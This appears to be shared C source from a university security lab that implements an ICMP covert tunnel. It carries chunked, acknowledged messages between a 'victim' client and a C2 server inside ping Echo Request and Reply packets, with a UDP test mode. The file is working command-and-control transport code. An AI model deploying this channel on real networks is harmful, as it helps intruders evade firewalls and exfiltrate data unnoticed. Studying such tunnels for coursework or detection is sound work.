/* BSIT. Лабораторная работа 3. Вариант 2 - ICMP-туннель. Общий код. */
#include "common.h"

/* ---------- инициализация Winsock ---------- */
int sock_init(void)
{
#ifdef _WIN32
    WSADATA wsa;
    return WSAStartup(MAKEWORD(2, 2), &wsa) == 0 ? 0 : -1;
#else
    return 0;
#endif
}

void sock_done(void)
{
#ifdef _WIN32
    WSACleanup();
#endif
}

/* ---------- raw ICMP socket ----------
 * В тестовом режиме TUN_TRANSPORT_UDP вместо raw ICMP используется UDP:
 * порт 47101 - запросы жертвы (Echo Request), 47102 - ответы C2 (Echo Reply).
 * Логика протокола туннеля при этом та же. */
SOCK_T raw_icmp_socket(void)
{
    SOCK_T s;
#ifdef TUN_TRANSPORT_UDP
    s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s == SOCK_INVALID)
        return SOCK_INVALID;
    {
        /* клиент слушает 47102 (принимает reply), C2 - 47101 (request).
         * Порт выбирается при bind в ep_init по роли. */
        struct timeval tv = { 0, 200000 };
        setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);
    }
    return s;
#else
    s = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
    if (s == SOCK_INVALID)
        return SOCK_INVALID;
#ifdef _WIN32
    {   /* таймаут приёма, чтобы recvfrom не блокировал навсегда */
        DWORD tmo = 200;
        setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char *)&tmo, sizeof tmo);
    }
#else
    {
        struct timeval tv = { 0, 200000 };
        setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);
    }
#endif
    return s;
#endif
}

uint16_t ip_checksum(const void *data, size_t len)
{
    const uint16_t *p = (const uint16_t *)data;
    uint32_t sum = 0;
    while (len > 1) { sum += *p++; len -= 2; }
    if (len == 1)
        sum += (uint16_t)*(const uint8_t *)p;
    while (sum >> 16)
        sum = (sum & 0xffff) + (sum >> 16);
    return (uint16_t)~sum;
}

/* ---------- отправка ICMP echo ----------
 * В режиме TUN_TRANSPORT_UDP пакет = 4-байтовый заголовок-имитация
 * (type, code, id, seq) + payload, UDP-порт назначения выбирается по типу:
 * request -> 47101, reply -> 47102. Приёмник слушает свой порт. */
int icmp_send_echo(SOCK_T s, uint32_t dst_ip_net, uint8_t icmp_type,
                   uint16_t id, uint16_t seq,
                   const void *payload, int payload_len)
{
#ifdef TUN_TRANSPORT_UDP
    uint8_t pkt[2048];
    struct sockaddr_in sa;
    int n, port = icmp_type == 8 ? 47101 : 47102;
    if (payload_len < 0 || payload_len > (int)(sizeof pkt - 4))
        return -1;
    pkt[0] = icmp_type;
    pkt[1] = 0;
    memcpy(pkt + 2, &id, 2);
    memcpy(pkt + 4, &seq, 2);
    if (payload_len)
        memcpy(pkt + 8 - 4, payload, payload_len);
    /* имитация ICMP-заголовка целиком: type code id seq (4+4) */
    pkt[0] = icmp_type; pkt[1] = 0;
    memcpy(pkt + 2, &id, 2);
    memcpy(pkt + 4, &seq, 2);
    memset(pkt + 6, 0, 2);
    if (payload_len)
        memcpy(pkt + 8, payload, payload_len);
    memset(&sa, 0, sizeof sa);
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = dst_ip_net;
    sa.sin_port = htons((uint16_t)port);
    n = sendto(s, (const char *)pkt, payload_len + 8, 0,
               (struct sockaddr *)&sa, sizeof sa);
    return n == payload_len + 8 ? 0 : -1;
#else
    uint8_t pkt[2048];
    struct icmp_hdr {
        uint8_t  type, code;
        uint16_t cksum, id, seqno;
    } *hdr = (struct icmp_hdr *)pkt;

    if (payload_len < 0 || payload_len > (int)(sizeof pkt - 8))
        return -1;
    hdr->type  = icmp_type;
    hdr->code  = 0;
    hdr->cksum = 0;
    hdr->id    = id;    /* id/seq - непрозрачные байты, обе стороны согласованы */
    hdr->seqno = seq;
    if (payload_len)
        memcpy(pkt + 8, payload, payload_len);
    hdr->cksum = ip_checksum(pkt, (size_t)payload_len + 8);

    {
        struct sockaddr_in sa;
        int n;
        memset(&sa, 0, sizeof sa);
        sa.sin_family = AF_INET;
        sa.sin_addr.s_addr = dst_ip_net;
        n = sendto(s, (const char *)pkt, payload_len + 8, 0,
                   (struct sockaddr *)&sa, sizeof sa);
        return n == payload_len + 8 ? 0 : -1;
    }
#endif
}

/* ---------- приём ICMP echo ----------
 * Raw-socket (и Linux, и Windows) отдаёт полный IP-пакет, поэтому
 * при необходимости срезаем IP-заголовок. Проверяем тип ICMP и
 * контрольную сумму. Возвращает также адрес источника.
 * В режиме TUN_TRANSPORT_UDP слушаем свой UDP-порт и читаем
 * имитацию ICMP-заголовка.
 * 0 - пакет получен, -1 - таймаут. */
int icmp_recv_echo(SOCK_T s, uint32_t expect_src, uint8_t expect_type,
                   long timeout_ms,
                   uint32_t *src_out, uint16_t *id, uint16_t *seq,
                   const uint8_t **payload, int *payload_len)
{
    static uint8_t buf[2048];
    long deadline = mono_ms() + timeout_ms;

    while (mono_ms() < deadline) {
        fd_set r;
        struct timeval tv;
        long left = deadline - mono_ms();
        if (left <= 0) break;
        tv.tv_sec = left / 1000;
        tv.tv_usec = (left % 1000) * 1000;
        FD_ZERO(&r);
        FD_SET(s, &r);
        if (select((int)s + 1, &r, NULL, NULL, &tv) <= 0)
            return -1;

        {
            struct sockaddr_in from;
            socklen_t flen = sizeof from;
            int n, off = 0, plen;
            const uint8_t *p;
#ifdef TUN_TRANSPORT_UDP
            uint16_t myport;
            {
                struct sockaddr_in me;
                socklen_t mel = sizeof me;
                if (getsockname(s, (struct sockaddr *)&me, &mel) != 0)
                    continue;
                myport = ntohs(me.sin_port);
            }
            n = recvfrom(s, (char *)buf, sizeof buf, 0,
                         (struct sockaddr *)&from, &flen);
            if (n <= 0)
                continue;
            if (n < 8)
                continue;
            /* имитация ICMP-заголовка: type code id seq cksum(2) */
            if (buf[0] != expect_type)
                continue;
            if (id)  *id  = *(const uint16_t *)(buf + 2);
            if (seq) *seq = *(const uint16_t *)(buf + 4);
            *payload = buf + 8;
            *payload_len = n - 8;
            if (src_out) *src_out = from.sin_addr.s_addr;
            (void)myport;
            return 0;
#else
            n = recvfrom(s, (char *)buf, sizeof buf, 0,
                         (struct sockaddr *)&from, &flen);
#endif
            if (n <= 0)
                continue;
            if (expect_src && from.sin_addr.s_addr != expect_src)
                continue;
            p = buf;
            plen = n;
            if ((buf[0] >> 4) == 4) {          /* IPv4: срезать заголовок */
                off = (buf[0] & 0x0f) * 4;
                p += off;
                plen -= off;
            } else {
                continue;                      /* ждём только IPv4 */
            }
            if (plen < 8 || p[0] != expect_type || p[1] != 0)
                continue;
            {   /* целостность: контрольная сумма ICMP */
                uint8_t tmp[2048];
                int hl = plen > (int)sizeof tmp ? (int)sizeof tmp : plen;
                memcpy(tmp, p, hl);
                if (ip_checksum(tmp, hl) != 0)
                    continue;
            }
            if (src_out) *src_out = from.sin_addr.s_addr;
            if (id)  *id  = *(const uint16_t *)(p + 4);
            if (seq) *seq = *(const uint16_t *)(p + 6);
            *payload = p + 8;
            *payload_len = plen - 8;
            return 0;
        }
    }
    return -1;
}

/* ---------- IP-утилиты ---------- */
uint32_t ip_from_string(const char *s)
{
    struct in_addr a;
    if (inet_pton(AF_INET, s, &a) != 1)
        return 0;
    return a.s_addr;
}

void ip_to_string(uint32_t ip_net, char *out, size_t outsz)
{
    struct in_addr a;
    a.s_addr = ip_net;
#ifdef _WIN32
    _snprintf(out, outsz, "%s", inet_ntoa(a));
    out[outsz - 1] = 0;
#else
    snprintf(out, outsz, "%s", inet_ntoa(a));
#endif
}

/* маршрут: какой локальный IP будет источником для данного назначения */
uint32_t ip_my_source(uint32_t dst_net)
{
    SOCK_T s = socket(AF_INET, SOCK_DGRAM, 0);
    struct sockaddr_in sa, lo;
    socklen_t lo_len = sizeof lo;
    uint32_t res;
    if (s == SOCK_INVALID)
        return 0;
    memset(&sa, 0, sizeof sa);
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = dst_net;
    sa.sin_port = htons(9);
    if (connect(s, (struct sockaddr *)&sa, sizeof sa) != 0) {
        sock_close(s);
        return 0;
    }
    if (getsockname(s, (struct sockaddr *)&lo, &lo_len) != 0) {
        sock_close(s);
        return 0;
    }
    res = lo.sin_addr.s_addr;
    sock_close(s);
    return res;
}

/* ---------- заголовок туннеля ---------- */
void tun_pack(uint8_t *buf, uint8_t type, uint8_t flags,
              uint16_t session, uint32_t seq, uint32_t total)
{
    memcpy(buf, TUN_MAGIC, TUN_MAGIC_LEN);
    buf[4] = type;
    buf[5] = flags;
    buf[6] = (uint8_t)(session >> 8);
    buf[7] = (uint8_t)session;
    buf[8]  = (uint8_t)(seq >> 24);
    buf[9]  = (uint8_t)(seq >> 16);
    buf[10] = (uint8_t)(seq >> 8);
    buf[11] = (uint8_t)seq;
    buf[12] = (uint8_t)(total >> 24);
    buf[13] = (uint8_t)(total >> 16);
    buf[14] = (uint8_t)(total >> 8);
    buf[15] = (uint8_t)total;
}

int tun_parse(const uint8_t *payload, int payload_len, tun_hdr *h)
{
    if (payload_len < TUN_HDR_LEN)
        return -1;
    if (memcmp(payload, TUN_MAGIC, TUN_MAGIC_LEN) != 0)
        return -1;
    h->type    = payload[4];
    h->flags   = payload[5];
    h->session = (uint16_t)(payload[6] << 8 | payload[7]);
    h->seq     = ((uint32_t)payload[8] << 24) | ((uint32_t)payload[9] << 16) |
                 ((uint32_t)payload[10] << 8) | (uint32_t)payload[11];
    h->total   = ((uint32_t)payload[12] << 24) | ((uint32_t)payload[13] << 16) |
                 ((uint32_t)payload[14] << 8) | (uint32_t)payload[15];
    if (h->type < TUN_TYPE_HELLO || h->type > TUN_TYPE_BYE)
        return -1;
    if (h->type == TUN_TYPE_DATA &&
        (h->total < TUN_HDR_LEN || h->total > TUN_MSG_MAX))
        return -1;
    return 0;
}

/* ---------- сборка сообщений ---------- */
void tun_reasm_reset(tun_reasm *r)
{
    memset(r, 0, sizeof *r);
}

int tun_reasm_put(tun_reasm *r, const tun_hdr *h,
                  const uint8_t *data, int dlen)
{
    uint32_t idx, off;
    int clen;
    if (h->type != TUN_TYPE_DATA)
        return -1;
    if (r->total != 0 && h->total != r->total)
        tun_reasm_reset(r);                    /* началось новое сообщение */
    if (r->total == 0) {
        r->total = h->total;
        r->started = mono_ms();
        r->nchunks = (h->total - TUN_HDR_LEN + TUN_CHUNK - 1) / TUN_CHUNK;
        if (r->nchunks == 0)
            r->nchunks = 1;
        if (r->nchunks > TUN_MAX_CHUNKS)
            return -1;
    }
    /* устаревшая недособранная сборка (узел уже отправил новое сообщение) */
    if (r->got < r->nchunks && mono_ms() - r->started > 30000)
        tun_reasm_reset(r);
    idx = h->seq;
    if (idx >= r->nchunks || dlen < 0)
        return -1;
    off = idx * TUN_CHUNK;
    clen = (int)(r->total - TUN_HDR_LEN) - (int)off;
    if (clen <= 0)
        return -1;
    if (clen > TUN_CHUNK)
        clen = TUN_CHUNK;
    if (dlen != clen)
        return -1;
    if (!r->have[idx]) {
        memcpy(r->buf + off, data, (size_t)clen);
        r->have[idx] = 1;
        r->got++;
    }
    return r->got == r->nchunks ? 1 : 0;
}

/* ---------- надёжная передача (stop-and-wait по чанкам) ---------- */
void ep_init(tun_ep *ep, SOCK_T fd, uint32_t peer, uint16_t session,
             int is_client)
{
    memset(ep, 0, sizeof *ep);
    ep->fd = fd;
    ep->peer = peer;
    ep->session = session;
    ep->my_type   = is_client ? 8 : 0;   /* клиент - Echo Request, C2 - Reply */
    ep->peer_type = is_client ? 0 : 8;
    ep->tx_dir = is_client ? TUN_FLAG_FROM_VICTIM : 0;
    ep->rx_dir = is_client ? 0 : TUN_FLAG_FROM_VICTIM;
    ep->icmp_id = (uint16_t)(session ^ (is_client ? 0x1F1F : 0x2E2E));
#ifdef TUN_TRANSPORT_UDP
    /* в UDP-режиме каждая сторона слушает порт по своей роли и
     * отправляет на порт роли напротив */
    {
        struct sockaddr_in sa;
        memset(&sa, 0, sizeof sa);
        sa.sin_family = AF_INET;
        sa.sin_addr.s_addr = INADDR_ANY;
        sa.sin_port = htons(is_client ? 47102 : 47101);
        if (bind(fd, (struct sockaddr *)&sa, sizeof sa) != 0) {
            fprintf(stderr, "bind UDP-порт не выполнен (errno %d)\n", errno);
        }
    }
#endif
}

static int send_ack(tun_ep *ep, uint32_t seq, uint16_t echo_seq)
{
    uint8_t ack[TUN_HDR_LEN];
    tun_pack(ack, TUN_TYPE_ACK, ep->tx_dir, ep->session, seq, 0);
    return icmp_send_echo(ep->fd, ep->peer, ep->my_type,
                          ep->icmp_id, echo_seq, ack, TUN_HDR_LEN);
}

/* отправить сообщение с ожиданием ACK на каждый чанк.
 * Пока ждём ACK, продолжаем отвечать на входящие DATA (re-ACK) и
 * Нумерация чанков локальна внутри сообщения (0..n-1): передача
 * stop-and-wait, следующее сообщение начинается только после
 * подтверждения всех чанков предыдущего. */
int ep_send_msg(tun_ep *ep, const void *msg, int len)
{
    int nchunks = len == 0 ? 1 : (len + TUN_CHUNK - 1) / TUN_CHUNK;
    int i;

    if (len < 0 || len > TUN_MSG_MAX - TUN_HDR_LEN)
        return -1;

    for (i = 0; i < nchunks; i++) {
        uint8_t out[TUN_HDR_LEN + TUN_CHUNK];
        int off = i * TUN_CHUNK;
        int clen = len - off > TUN_CHUNK ? TUN_CHUNK : len - off;
        int attempt, acked = 0;

        if (clen < 0)
            clen = 0;
        tun_pack(out, TUN_TYPE_DATA, ep->tx_dir, ep->session,
                 (uint32_t)i, (uint32_t)(TUN_HDR_LEN + len));
        if (clen)
            memcpy(out + TUN_HDR_LEN, (const char *)msg + off, (size_t)clen);

        for (attempt = 0; attempt < TUN_ACK_RETRIES && !acked; attempt++) {
            long dl = mono_ms() + TUN_ACK_TIMEOUT_MS;
            icmp_send_echo(ep->fd, ep->peer, ep->my_type,
                           ep->icmp_id, (uint16_t)(ep->icmp_seq + i),
                           out, TUN_HDR_LEN + clen);
            while (mono_ms() < dl) {
                const uint8_t *pl;
                int plen;
                uint32_t src;
                uint16_t rid, rseq;
                tun_hdr h;

                if (icmp_recv_echo(ep->fd, ep->peer, ep->peer_type,
                                   dl - mono_ms(), &src, &rid, &rseq,
                                   &pl, &plen) != 0)
                    break;
                if (tun_parse(pl, plen, &h) != 0 ||
                    h.session != ep->session || h.flags != ep->rx_dir)
                    continue;

                if (h.type == TUN_TYPE_ACK && h.seq == (uint32_t)i) {
                    acked = 1;
                    break;
                }
                if (h.type == TUN_TYPE_BYE) {
                    /* узел завершает сеанс: подтверждаем и выходим */
                    send_ack(ep, h.seq, rseq);
                    ep->peer_closed = 1;
                    return -1;
                }
                if (h.type == TUN_TYPE_DATA) {
                    /* не теряем входящее сообщение во время отправки */
                    int rc = tun_reasm_put(&ep->rx, &h, pl + TUN_HDR_LEN,
                                           plen - TUN_HDR_LEN);
                    send_ack(ep, h.seq, rseq);
                    if (rc == 1) {
                        int mlen = (int)(ep->rx.total - TUN_HDR_LEN);
                        if (mlen > (int)sizeof ep->pending)
                            mlen = (int)sizeof ep->pending;
                        memcpy(ep->pending, ep->rx.buf, (size_t)mlen);
                        ep->pending_len = mlen;
                        tun_reasm_reset(&ep->rx);
                    }
                }
                if (h.type == TUN_TYPE_HELLO)
                    send_ack(ep, h.seq, rseq);
            }
        }
        if (!acked)
            return -1;                     /* узел не отвечает */
    }
    ep->icmp_seq += (uint16_t)nchunks;
    return 0;
}

/* приём сообщения: собираем чанки, на каждый отвечаем ACK.
 * Сначала отдаём pending (сообщение, принятое во время отправки).
 * >0 - длина сообщения, 0 - таймаут, -2 - получен BYE. */
int ep_recv_msg(tun_ep *ep, void *out, int outmax, long timeout_ms)
{
    long deadline;

    if (ep->peer_closed)
        return -2;

    if (ep->pending_len > 0) {
        int n = ep->pending_len;
        if (n > outmax)
            n = outmax;
        memcpy(out, ep->pending, (size_t)n);
        ep->pending_len = 0;
        return n;
    }

    deadline = mono_ms() + timeout_ms;
    tun_reasm_reset(&ep->rx);

    while (mono_ms() < deadline) {
        const uint8_t *pl;
        int plen;
        uint32_t src;
        uint16_t rid, rseq;
        tun_hdr h;

        if (icmp_recv_echo(ep->fd, ep->peer, ep->peer_type,
                           deadline - mono_ms(), &src, &rid, &rseq,
                           &pl, &plen) != 0)
            return 0;                              /* таймаут */
        if (tun_parse(pl, plen, &h) != 0)
            continue;                              /* не наш пакет */
        if (h.session != ep->session || h.flags != ep->rx_dir)
            continue;

        if (h.type == TUN_TYPE_ACK)
            continue;
        if (h.type == TUN_TYPE_HELLO || h.type == TUN_TYPE_BYE) {
            send_ack(ep, h.seq, rseq);
            if (h.type == TUN_TYPE_BYE)
                return -2;
            continue;
        }
        if (h.type == TUN_TYPE_DATA) {
            int rc = tun_reasm_put(&ep->rx, &h, pl + TUN_HDR_LEN,
                                   plen - TUN_HDR_LEN);
            send_ack(ep, h.seq, rseq);
            if (rc == 1) {
                int mlen = (int)(ep->rx.total - TUN_HDR_LEN);
                if (mlen > outmax)
                    mlen = outmax;
                memcpy(out, ep->rx.buf, (size_t)mlen);
                tun_reasm_reset(&ep->rx);
                return mlen;
            }
        }
    }
    return 0;
}

/* ---------- утилиты ---------- */
void now_string(char *buf, size_t sz)
{
    time_t t = time(NULL);
    struct tm *tm = localtime(&t);
    strftime(buf, sz, "%Y-%m-%d %H:%M:%S", tm);
}

long mono_ms(void)
{
#ifdef _WIN32
    return (long)GetTickCount64();
#else
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
#endif
}
